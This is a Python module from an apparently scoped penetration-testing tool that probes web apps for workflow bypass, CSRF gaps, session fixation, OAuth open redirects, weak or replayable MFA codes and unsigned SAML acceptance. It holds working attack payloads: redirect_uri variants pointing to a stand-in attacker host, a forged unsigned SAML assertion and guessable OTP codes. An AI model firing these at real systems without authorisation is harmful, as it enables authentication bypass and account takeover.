"""State-machine and authentication-flow probes.

Every network request still goes through ``http_request`` so scope is enforced
on redirects and evidence is captured. The wrappers add the workflow logic:
state transitions, CSRF token handling, session-fixation replay, OAuth redirect
validation, MFA code handling, and SAML/SSO signature enforcement.
"""

from __future__ import annotations

import base64
import copy
import json
import re
import time
from datetime import datetime, timedelta, timezone
from typing import Any
from urllib.parse import parse_qsl, quote_plus, urlencode, urlsplit, urlunsplit

from .base import ToolContext, ToolResult, ToolSpec
from ..cookies import CookieJar
from ..reason.fsm import LATE_ACTIONS, infer_fsm, plan_out_of_order, plan_sequence
from ..util import json_dumps

WRITE_METHODS = {"POST", "PUT", "PATCH", "DELETE"}
CSRF_NAME_RE = re.compile(r"(csrf|xsrf|authenticity|token)", re.I)
CSRF_INPUT_RE = re.compile(
    r'<input\b[^>]*name=["\']([^"\']+)["\'][^>]*value=["\']([^"\']*)["\']',
    re.I | re.S,
)
CSRF_REVERSED_RE = re.compile(
    r'<input\b[^>]*value=["\']([^"\']*)["\'][^>]*name=["\']([^"\']+)["\']',
    re.I | re.S,
)
META_CSRF_RE = re.compile(r'<meta\b[^>]*name=["\'](?:csrf-token|_csrf)["\'][^>]*content=["\']([^"\']+)["\']', re.I)
ERROR_MARKERS = (
    "invalid",
    "denied",
    "forbidden",
    "expired",
    "missing",
    "required",
    "unauthorized",
    "not allowed",
    "csrf",
    "signature",
)
SESSION_COOKIE_HINTS = ("sess", "sid", "jsession", "phpsess", "auth", "token", "connect.sid")


# --------------------------------------------------------------------- helpers


def _payload(result: Any) -> dict[str, Any]:
    try:
        data = json.loads(result.content)
        return data if isinstance(data, dict) else {}
    except (json.JSONDecodeError, AttributeError, TypeError):
        return {}


def _status(result: Any) -> int | None:
    value = _payload(result).get("status")
    return int(value) if isinstance(value, int) else None


def _location(result: Any) -> str:
    return _headers(result).get("location", "")


def _body(result: Any) -> str:
    return str(_payload(result).get("body_preview") or "")


def _evidence(result: Any) -> str | None:
    return _payload(result).get("evidence_id") or getattr(result, "evidence_id", None)


def _headers(result: Any) -> dict[str, str]:
    headers = _payload(result).get("headers")
    if isinstance(headers, dict):
        return {str(k).lower(): str(v) for k, v in headers.items()}
    if isinstance(headers, list):
        return {str(k).lower(): str(v) for k, v in headers}
    return {}


def _active_or_error(ctx: ToolContext, method: str) -> ToolResult | None:
    if method.upper() not in WRITE_METHODS:
        return None
    if not getattr(ctx.config, "allow_active", False):
        return ToolResult("active/write testing is disabled (use --allow-active or auto mode)", is_error=True)
    if not ctx.scope.action_allowed("write"):
        return ToolResult("scope does not allow write/exploit actions", is_error=True)
    return None


def _fetch(ctx: ToolContext, url: str, method: str = "GET", body: Any = None, headers: dict[str, str] | None = None, follow: bool = False) -> Any:
    args = {
        "url": url,
        "method": method,
        "headers": headers or {},
        "body": body,
        "timeout": 20,
        "follow_redirects": follow,
    }
    if ctx.policy is not None:
        spec = ctx.registry.get("http_request")
        if spec is not None:
            allowed, reason = ctx.policy.require(spec, args)
            if not allowed:
                return ToolResult(f"DENIED: {reason}", is_error=True, meta={"denied": True})
    return ctx.registry.execute("http_request", args, ctx)


def _fetch_form(ctx: ToolContext, url: str, method: str, fields: dict[str, Any]) -> Any:
    values = fields if isinstance(fields, dict) else {}
    return _fetch(
        ctx,
        url,
        method,
        urlencode({str(k): str(v) for k, v in values.items()}),
        {"Content-Type": "application/x-www-form-urlencoded"},
    )


def _set_query(url: str, name: str, value: str) -> str:
    parts = urlsplit(url)
    query = dict(parse_qsl(parts.query, keep_blank_values=True))
    query[name] = value
    return urlunsplit((parts.scheme, parts.netloc, parts.path, urlencode(query), parts.fragment))


def _extract_csrf(html: str) -> tuple[str, str, list[tuple[str, str]]]:
    fields: list[tuple[str, str]] = []
    for match in CSRF_INPUT_RE.finditer(html or ""):
        name, value = match.group(1), match.group(2)
        fields.append((name, value))
    for match in CSRF_REVERSED_RE.finditer(html or ""):
        value, name = match.group(1), match.group(2)
        if (name, value) not in fields:
            fields.append((name, value))
    for name, value in fields:
        if CSRF_NAME_RE.search(name):
            return name, value, fields
    meta = META_CSRF_RE.search(html or "")
    if meta:
        return "csrf-token", meta.group(1), fields
    return "", "", fields


def _session_cookies(jar: CookieJar, host: str) -> dict[str, str]:
    values = (jar.export() or {}).get(host.lower()) or {}
    return {name: value for name, value in values.items() if any(hint in name.lower() for hint in SESSION_COOKIE_HINTS)}


def _cookie_snapshot(jar: CookieJar) -> dict[str, Any]:
    return jar.export()


def _same_cookie_value(before: dict[str, str], after: dict[str, str]) -> list[str]:
    return sorted(name for name, value in before.items() if after.get(name) == value)


def _markers(body: str) -> list[str]:
    lowered = (body or "").lower()
    return [marker for marker in ERROR_MARKERS if marker in lowered]


def _accepts(status: int | None, body: str) -> bool:
    if status is None:
        return False
    if 200 <= status < 400:
        return not any(
            marker in (body or "").lower()
            for marker in ("invalid", "denied", "forbidden", "expired", "signature required", "error", "failed")
        )
    return False


# ----------------------------------------------------------------------- tools


def build_state_tools() -> list[ToolSpec]:
    def fsm_infer(ctx: ToolContext, args: dict[str, Any]) -> ToolResult:
        if ctx.graph is None:
            return ToolResult("graph is not available", is_error=True)
        fsm = infer_fsm(ctx.graph)
        return ToolResult(json_dumps({"fsm": fsm, "objects": list((fsm.get("objects") or {}).keys())}))

    def fsm_probe(ctx: ToolContext, args: dict[str, Any]) -> ToolResult:
        if ctx.graph is None:
            return ToolResult("graph is not available", is_error=True)
        fsm = infer_fsm(ctx.graph)
        object_name = str(args.get("object_name") or "").strip() or None
        sequence = plan_sequence(fsm, object_name)
        if not sequence:
            return ToolResult("no inferred state transitions; ingest an OpenAPI spec or observe action paths first", is_error=True)
        limit = min(max(int(args.get("limit") or 6), 1), 12)
        transitions = plan_out_of_order(fsm, object_name, limit=limit)
        object_id = str(args.get("object_id") or "1")
        base_body = args.get("body") if isinstance(args.get("body"), dict) else {}
        headers = args.get("headers") if isinstance(args.get("headers"), dict) else {}
        results = []
        accepted_late: list[dict[str, Any]] = []
        for transition in transitions:
            url = str(transition.get("url") or "").replace("{id}", object_id).replace("{uuid}", object_id)
            if not url:
                results.append({"action": transition.get("action"), "error": "no inferred URL"})
                continue
            method = str(transition.get("method") or "POST").upper()
            blocked = _active_or_error(ctx, method)
            if blocked:
                results.append({"action": transition.get("action"), "url": url, "method": method, "error": blocked.content})
                continue
            result = _fetch(ctx, url, method, base_body if method in WRITE_METHODS else None, headers)
            payload = _payload(result)
            status = payload.get("status")
            body = str(payload.get("body_preview") or "")
            accepted = _accepts(status, body)
            item = {
                "action": transition.get("action"),
                "order": transition.get("order"),
                "url": url,
                "method": method,
                "status": status,
                "accepted": accepted,
                "markers": _markers(body),
                "is_error": result.is_error,
                "evidence_id": payload.get("evidence_id"),
            }
            results.append(item)
            if accepted and transition.get("action") in LATE_ACTIONS:
                accepted_late.append(item)
        return ToolResult(
            json_dumps(
                {
                    "object": transitions[0].get("object") if transitions else "",
                    "sequence": [item.get("action") for item in sequence],
                    "tested": [item.get("action") for item in transitions],
                    "out_of_order_results": results,
                    "out_of_order_accepted": accepted_late,
                    "differential": bool(accepted_late),
                }
            )
        )

    def csrf_probe(ctx: ToolContext, args: dict[str, Any]) -> ToolResult:
        page_url = str(args.get("page_url") or args.get("url") or "").strip()
        submit_url = str(args.get("submit_url") or page_url).strip()
        if not page_url:
            return ToolResult("page_url is required", is_error=True)
        page = _fetch(ctx, page_url, "GET")
        if page.is_error:
            return page
        html = _body(page)
        token_name, token_value, form_fields = _extract_csrf(html)
        fields = args.get("fields") or {}
        if not isinstance(fields, dict):
            fields = {}
        method = str(args.get("method") or "POST").upper()
        blocked = _active_or_error(ctx, method)
        if blocked:
            return blocked
        without = _fetch_form(ctx, submit_url, method, fields)
        with_token = None
        if token_name and token_value:
            with_token = _fetch_form(ctx, submit_url, method, {**fields, token_name: token_value})
        without_status = _status(without)
        with_status = _status(with_token) if with_token is not None else None
        without_body = _body(without)
        with_body = _body(with_token) if with_token is not None else ""
        without_rejected = (without_status or 0) >= 400 or any(marker in without_body.lower() for marker in ("csrf", "token", "invalid", "required"))
        with_accepted = with_status is not None and 200 <= with_status < 400 and not any(
            marker in with_body.lower() for marker in ("csrf", "invalid token", "forbidden")
        )
        enforced = bool(token_name and without_rejected and with_accepted)
        return ToolResult(
            json_dumps(
                {
                    "page_url": page_url,
                    "submit_url": submit_url,
                    "method": method,
                    "token_found": bool(token_name and token_value),
                    "token_name": token_name,
                    "form_fields": [name for name, _ in form_fields][:20],
                    "without_token_status": without_status,
                    "with_token_status": with_status,
                    "without_token_markers": _markers(without_body),
                    "with_token_markers": _markers(with_body),
                    "csrf_likely_enforced": enforced,
                    "candidate": bool(token_name and not enforced),
                    "evidence_ids": [item for item in (_evidence(page), _evidence(without), _evidence(with_token)) if item],
                }
            )
        )

    def session_fixation_probe(ctx: ToolContext, args: dict[str, Any]) -> ToolResult:
        identity = str(args.get("identity") or "").strip()
        item = (ctx.config.identities or {}).get(identity) or {}
        recipe = item.get("login") if isinstance(item, dict) else None
        if not isinstance(recipe, dict) or not recipe.get("url"):
            return ToolResult("identity has no login recipe (url/method/body)", is_error=True)
        check_url = str(args.get("check_url") or args.get("url") or "").strip()
        if not check_url:
            return ToolResult("check_url is required", is_error=True)
        login_url = str(recipe.get("url") or "")
        login_method = str(recipe.get("method") or "POST").upper()
        if login_method in WRITE_METHODS:
            blocked = _active_or_error(ctx, login_method)
            if blocked:
                return blocked
        host = (urlsplit(check_url).hostname or "").lower()
        # Start a clean jar, learn the session cookie from a pre-auth page, then
        # plant an attacker-chosen value and see whether login reuses it.
        jar = CookieJar()
        probe_ctx = copy.copy(ctx)
        probe_ctx.cookies = jar
        pre = _fetch(probe_ctx, check_url, "GET")
        pre_cookies = _session_cookies(jar, host)
        if not pre_cookies and login_url:
            _fetch(probe_ctx, login_url, "GET")
            pre_cookies = _session_cookies(jar, host)
        cookie_name = next(iter(pre_cookies), "")
        planted = ""
        plant_error = ""
        if cookie_name:
            planted = "redloop_fixation_probe"
            jar.set(host, cookie_name, planted)
        login_ctx = copy.copy(ctx)
        login_ctx.cookies = jar
        login_body = recipe.get("body") or {}
        if bool(recipe.get("form")) or str(recipe.get("body_format") or "").lower() == "form":
            login = _fetch_form(login_ctx, login_url, login_method, login_body)
        else:
            login = _fetch(
                login_ctx,
                login_url,
                login_method,
                login_body,
                recipe.get("headers") or {},
            )
        post_ctx = copy.copy(ctx)
        post_ctx.cookies = jar
        post = _fetch(post_ctx, check_url, "GET")
        post_cookies = _session_cookies(jar, host)
        shared = _same_cookie_value({cookie_name: planted} if cookie_name else {}, post_cookies)
        fixation = bool(
            cookie_name
            and planted
            and shared
            and _status(pre) != 200
            and _status(post) in {200, 201, 202, 204}
        )
        if not cookie_name:
            plant_error = "no session-like cookie was set before login; check_url may not be a session entry point"
        return ToolResult(
            json_dumps(
                {
                    "identity": identity,
                    "check_url": check_url,
                    "login_url": login_url,
                    "cookie_name": cookie_name,
                    "planted_value": planted,
                    "pre_status": _status(pre),
                    "login_status": _status(login),
                    "post_status": _status(post),
                    "pre_session_cookies": pre_cookies,
                    "post_session_cookies": post_cookies,
                    "shared_values": shared,
                    "fixation_suspected": fixation,
                    "note": plant_error,
                    "cookies": _cookie_snapshot(jar),
                    "evidence_ids": [v for v in (_evidence(pre), _evidence(login), _evidence(post)) if v],
                }
            )
        )

    def oauth_redirect_probe(ctx: ToolContext, args: dict[str, Any]) -> ToolResult:
        authorize = str(args.get("authorize_url") or args.get("url") or "").strip()
        if not authorize:
            return ToolResult("authorize_url is required", is_error=True)
        parts = urlsplit(authorize)
        host = parts.hostname or "target.example"
        attacker = "evil.example"
        candidates = [str(item) for item in (args.get("redirect_uris") or [])]
        if not candidates:
            candidates = [
                f"https://{attacker}/callback",
                f"https://{host}.{attacker}/callback",
                f"https://{attacker}/{host}",
                f"https://{host}@{attacker}/callback",
                f"//{attacker}/callback",
                f"https://{attacker}%2f@{host}/callback",
            ]
        results = []
        accepted = []
        for candidate in candidates:
            if "{redirect_uri}" in authorize:
                url = authorize.replace("{redirect_uri}", candidate)
            else:
                url = _set_query(authorize, "redirect_uri", candidate)
            if args.get("state"):
                url = _set_query(url, "state", str(args["state"]))
            if args.get("client_id"):
                url = _set_query(url, "client_id", str(args["client_id"]))
            result = _fetch(ctx, url, "GET", follow=False)
            payload = _payload(result)
            location = ""
            for key, value in (_headers(result) or {}).items():
                if key == "location":
                    location = value
            accepted_here = bool(
                payload.get("status") in {301, 302, 303, 307, 308}
                and location
                and (attacker in urlsplit(location).netloc.lower() or attacker in urlsplit(location).path.lower())
            )
            item = {
                "redirect_uri": candidate,
                "url": url,
                "status": payload.get("status"),
                "location": location,
                "accepted": accepted_here,
                "is_error": result.is_error,
                "evidence_id": payload.get("evidence_id"),
            }
            results.append(item)
            if accepted_here:
                accepted.append(item)
        return ToolResult(
            json_dumps(
                {
                    "authorize_url": authorize,
                    "results": results,
                    "accepted": accepted,
                    "redirect_acceptance": bool(accepted),
                    "differential": bool(accepted),
                }
            )
        )

    def mfa_probe(ctx: ToolContext, args: dict[str, Any]) -> ToolResult:
        url = str(args.get("url") or "").strip()
        if not url:
            return ToolResult("url is required", is_error=True)
        method = str(args.get("method") or "POST").upper()
        blocked = _active_or_error(ctx, method)
        if blocked:
            return blocked
        code_field = str(args.get("code_field") or "code")
        extra = args.get("extra_fields") or {}
        if not isinstance(extra, dict):
            extra = {}
        codes = [str(item) for item in (args.get("codes") or ["", "000000", "123456", "111111"])][:10]
        results = []
        weak = []
        for code in codes:
            body = {**extra, code_field: code}
            result = _fetch(ctx, url, method, body)
            payload = _payload(result)
            body_text = str(payload.get("body_preview") or "")
            accepted = _accepts(payload.get("status"), body_text + " " + _location(result))
            item = {
                "code": code,
                "status": payload.get("status"),
                "accepted": accepted,
                "markers": _markers(body_text),
                "evidence_id": payload.get("evidence_id"),
            }
            results.append(item)
            if accepted and code in {"", "000000", "123456", "111111"}:
                weak.append(item)
        valid_code = str(args.get("valid_code") or "")
        replay = None
        if valid_code:
            first = _fetch(ctx, url, method, {**extra, code_field: valid_code})
            second = _fetch(ctx, url, method, {**extra, code_field: valid_code})
            replay = {
                "first_status": _status(first),
                "second_status": _status(second),
                "replay_accepted": _accepts(_status(second), _body(second)),
                "evidence_ids": [v for v in (_evidence(first), _evidence(second)) if v],
            }
        return ToolResult(
            json_dumps(
                {
                    "url": url,
                    "code_field": code_field,
                    "results": results,
                    "weak_codes_accepted": weak,
                    "replay": replay,
                    "differential": bool(weak) or bool(replay and replay.get("replay_accepted")),
                }
            )
        )

    def sso_probe(ctx: ToolContext, args: dict[str, Any]) -> ToolResult:
        raw_url = str(args.get("url") or "").strip()
        metadata_url = str(args.get("metadata_url") or "").strip()
        acs_url = str(args.get("acs_url") or "").strip()
        metadata = ""
        if not acs_url and not metadata_url and raw_url:
            if "metadata" in raw_url.lower():
                metadata_url = raw_url
            else:
                acs_url = raw_url
        if metadata_url:
            fetched = _fetch(ctx, metadata_url, "GET")
            if not fetched.is_error:
                metadata = _body(fetched)
            if not acs_url and metadata:
                match = re.search(
                    r'<(?:\w+:)?AssertionConsumerService\b[^>]*\bLocation=["\']([^"\']+)["\']',
                    metadata,
                    re.I,
                )
                if match:
                    acs_url = match.group(1)
        if not acs_url:
            return ToolResult("acs_url is required (or provide metadata_url with an ACS Location)", is_error=True)
        blocked = _active_or_error(ctx, "POST")
        if blocked:
            return blocked
        now = datetime.now(timezone.utc)
        not_before = (now - timedelta(minutes=5)).strftime("%Y-%m-%dT%H:%M:%SZ")
        not_after = (now + timedelta(minutes=10)).strftime("%Y-%m-%dT%H:%M:%SZ")
        audience = str(args.get("audience") or urlsplit(acs_url).netloc or "redloop")
        name_id = str(args.get("name_id") or "redloop-probe@example.invalid")
        assertion_id = f"_redloop{int(time.time())}"
        assertion = f"""<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" ID="{assertion_id}" Version="2.0" IssueInstant="{not_before}" Destination="{acs_url}">
  <saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">https://redloop.invalid/metadata</saml:Issuer>
  <saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="{assertion_id}a" Version="2.0" IssueInstant="{not_before}">
    <saml:Issuer>https://redloop.invalid/metadata</saml:Issuer>
    <saml:Subject><saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">{name_id}</saml:NameID></saml:Subject>
    <saml:Conditions NotBefore="{not_before}" NotOnOrAfter="{not_after}"><saml:AudienceRestriction><saml:Audience>{audience}</saml:Audience></saml:AudienceRestriction></saml:Conditions>
    <saml:AuthnStatement AuthnInstant="{not_before}"><saml:AuthnContext><saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:PasswordProtectedTransport</saml:AuthnContextClassRef></saml:AuthnContext></saml:AuthnStatement>
  </saml:Assertion>
</samlp:Response>"""
        encoded = base64.b64encode(assertion.encode("utf-8")).decode("ascii")
        result = _fetch(
            ctx,
            acs_url,
            "POST",
            "SAMLResponse=" + quote_plus(encoded) + "&RelayState=redloop",
            {"Content-Type": "application/x-www-form-urlencoded"},
        )
        payload = _payload(result)
        body = str(payload.get("body_preview") or "")
        status = payload.get("status")
        location = _headers(result).get("location", "")
        rejected_location = any(token in location.lower() for token in ("login", "error", "denied", "fail"))
        accepted = (_accepts(status, body) or status in {301, 302, 303}) and not rejected_location
        return ToolResult(
            json_dumps(
                {
                    "acs_url": acs_url,
                    "metadata_url": metadata_url,
                    "metadata_has_signing_cert": bool(re.search(r"<(?:ds:)?X509Certificate", metadata, re.I)),
                    "metadata_acs": acs_url,
                    "unsigned_assertion_sent": True,
                    "status": status,
                    "location": _headers(result).get("location", ""),
                    "markers": _markers(body),
                    "unsigned_accepted": accepted,
                    "differential": accepted,
                    "evidence_id": payload.get("evidence_id"),
                }
            )
        )

    return [
        ToolSpec(
            name="fsm_infer",
            description="Infer object state machines from OpenAPI state edges and observed action paths.",
            parameters={"type": "object", "properties": {}},
            handler=fsm_infer,
            action="local",
        ),
        ToolSpec(
            name="fsm_probe",
            description="Execute inferred state transitions in reverse order to test workflow guards.",
            parameters={
                "type": "object",
                "properties": {
                    "url": {"type": "string"},
                    "object_name": {"type": "string"},
                    "object_id": {"type": "string"},
                    "limit": {"type": "integer"},
                    "body": {"type": "object"},
                    "headers": {"type": "object"},
                },
                "required": ["url"],
            },
            handler=fsm_probe,
            action="local",
        ),
        ToolSpec(
            name="csrf_probe",
            description="Extract a CSRF token from a form page and compare a state-changing submit with and without it.",
            parameters={
                "type": "object",
                "properties": {
                    "url": {"type": "string"},
                    "page_url": {"type": "string"},
                    "submit_url": {"type": "string"},
                    "method": {"type": "string", "enum": ["POST", "PUT", "PATCH"]},
                    "fields": {"type": "object"},
                },
                "required": ["url"],
            },
            handler=csrf_probe,
            action="local",
        ),
        ToolSpec(
            name="session_fixation_probe",
            description="Plant an attacker-chosen session cookie, log in with a configured identity, and check whether it survives authentication.",
            parameters={
                "type": "object",
                "properties": {"url": {"type": "string"}, "identity": {"type": "string"}, "check_url": {"type": "string"}},
                "required": ["url", "identity"],
            },
            handler=session_fixation_probe,
            action="local",
        ),
        ToolSpec(
            name="oauth_redirect_probe",
            description="Test whether an OAuth/OIDC authorize endpoint accepts attacker-controlled redirect_uri variants.",
            parameters={
                "type": "object",
                "properties": {
                    "url": {"type": "string"},
                    "authorize_url": {"type": "string"},
                    "redirect_uris": {"type": "array", "items": {"type": "string"}},
                    "client_id": {"type": "string"},
                    "state": {"type": "string"},
                },
                "required": ["url"],
            },
            handler=oauth_redirect_probe,
            action="local",
        ),
        ToolSpec(
            name="mfa_probe",
            description="Test an MFA/OTP endpoint with empty and placeholder codes; optionally replay a valid code.",
            parameters={
                "type": "object",
                "properties": {
                    "url": {"type": "string"},
                    "method": {"type": "string", "enum": ["POST", "PUT", "PATCH"]},
                    "code_field": {"type": "string"},
                    "codes": {"type": "array", "items": {"type": "string"}},
                    "extra_fields": {"type": "object"},
                    "valid_code": {"type": "string"},
                },
                "required": ["url"],
            },
            handler=mfa_probe,
            action="local",
        ),
        ToolSpec(
            name="sso_probe",
            description="Read SAML metadata and test whether an ACS accepts an unsigned assertion for a marker identity.",
            parameters={
                "type": "object",
                "properties": {
                    "url": {"type": "string"},
                    "metadata_url": {"type": "string"},
                    "acs_url": {"type": "string"},
                    "audience": {"type": "string"},
                    "name_id": {"type": "string"},
                },
                "required": ["url"],
            },
            handler=sso_probe,
            action="local",
        ),
    ]
